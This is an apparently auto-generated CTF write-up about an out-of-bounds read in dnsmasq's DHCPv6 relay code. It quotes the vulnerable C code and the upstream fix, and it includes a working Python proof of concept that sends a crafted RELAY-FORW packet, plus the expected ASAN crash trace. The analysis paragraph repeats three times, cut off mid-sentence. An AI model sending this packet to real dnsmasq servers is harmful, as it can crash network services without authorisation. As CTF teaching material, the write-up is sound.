# VULN#002 — dnsmasq DHCPv6 relay: zero-length relay message OOB read

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9E81456F694787C0`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: VULN002.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/VULN002.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

VULN#002 — Acme Gateway's DHCPv6 relay is built on a real, unmodified, open-source DHCP/DNS forwarder, at a real revision. The handout is the exact dnsmasq source tree the target is built from. The service accepts a 4-byte big-endian length followed by a raw packet, feeds it to the dnsmasq DHCPv6 path, and reports whether the process crashed. A crash that matches the challenge's target bug returns the flag.

## Concept

VULN#002 — Acme Gateway's DHCPv6 relay is built on a real, unmodified, open-source DHCP/DNS forwarder, at a real revision. The handout is the exact dnsmasq source tree the target is built from. The service accepts a 4-byte big-endian length followed by a raw packet, feeds it to the dnsmasq DHCPv6 path, and reports whether the process crashed. A crash that matches the challenge's target bug returns the flag.

## Objective

Reproduce the documented solution for VULN#002 — dnsmasq DHCPv6 relay: zero-length relay message OOB read and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The bug
- The bug (command 2)
- The bug (command 3)
- PoC

## Tools

python, git

## Phases

### analysis: The bug

In src/rfc3315.c, dhcp6_maybe_relay() starts with: It dereferences the first byte before checking that the packet is at least four bytes — the DHCPv6 message header is four bytes (type + 3-byte transaction ID). A RELAY-FORW (type 12) carrying an OPTION6_RELAY_MSG (code 9) of length zero reaches the recursive call at line 255 with sz = 0: The recursive call then reads *inbuff from a zero-length buffer — a one-byte out-of-bounds read just past the receive allocation. The upstream fix is: before th

```c
static int dhcp6_maybe_relay(struct state *state,
                             void *inbuff, size_t sz,
                             struct in6_addr *client_addr,
                             int is_unicast, time_t now)
{
  void *p = inbuff;
  ...
  unsigned int msg_type = *((unsigned char *)p);
```

### analysis: The bug (command 2)

In src/rfc3315.c, dhcp6_maybe_relay() starts with: It dereferences the first byte before checking that the packet is at least four bytes — the DHCPv6 message header is four bytes (type + 3-byte transaction ID). A RELAY-FORW (type 12) carrying an OPTION6_RELAY_MSG (code 9) of length zero reaches the recursive call at line 255 with sz = 0: The recursive call then reads *inbuff from a zero-length buffer — a one-byte out-of-bounds read just past the receive allocation. The upstream fix is: before th

```c
if (dhcp6_maybe_relay(state, p + 4, opt_len, client_addr, 0, now))
```

### analysis: The bug (command 3)

In src/rfc3315.c, dhcp6_maybe_relay() starts with: It dereferences the first byte before checking that the packet is at least four bytes — the DHCPv6 message header is four bytes (type + 3-byte transaction ID). A RELAY-FORW (type 12) carrying an OPTION6_RELAY_MSG (code 9) of length zero reaches the recursive call at line 255 with sz = 0: The recursive call then reads *inbuff from a zero-length buffer — a one-byte out-of-bounds read just past the receive allocation. The upstream fix is: before th

```c
if (sz < 4)
  return 0;
```

### analysis: PoC

Local verification against an ASAN build of the provided tree: The remote harness confirms the target signature:

```python
import socket

HOST, PORT = "{target_ip}", 7026
link = socket.inet_pton(socket.AF_INET6, "fd00::1")
peer = socket.inet_pton(socket.AF_INET6, "fd00::1")

pkt  = bytes([12, 0]) + link + peer
pkt += (50).to_bytes(2, "big") + (507).to_bytes(2, "big") + b"A" * 507
pkt += (9).to_bytes(2, "big") + (0).to_bytes(2, "big")
assert len(pkt) == 549

s = socket.create_connection((HOST, PORT), timeout=10)
s.sendall(len(pkt).to_bytes(4, "big") + pkt)
print(s.recv(4096).decode(errors="replace"))
```

**Expected:** ==ERROR: AddressSanitizer: heap-buffer-overflow on address ...
READ of size 1
    #0 dhcp6_maybe_relay src/rfc3315.c:115
    #1 dhcp6_maybe_relay src/rfc3315.c:255
    #2 dhcp6_reply src/rfc3315.c:...
...
status: confirmed
FLAG: <REDACTED_FLAG>

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `VULN002.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/VULN002.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
